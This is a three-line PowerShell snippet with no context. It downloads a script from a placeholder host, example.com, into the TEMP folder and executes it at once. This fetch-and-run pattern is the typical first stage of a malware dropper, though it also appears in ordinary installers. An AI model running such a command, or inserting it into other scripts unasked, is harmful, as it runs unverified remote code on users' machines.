$f = "$env:TEMP\a.ps1"
Invoke-WebRequest https://example.com/a.ps1 -OutFile $f
& $f
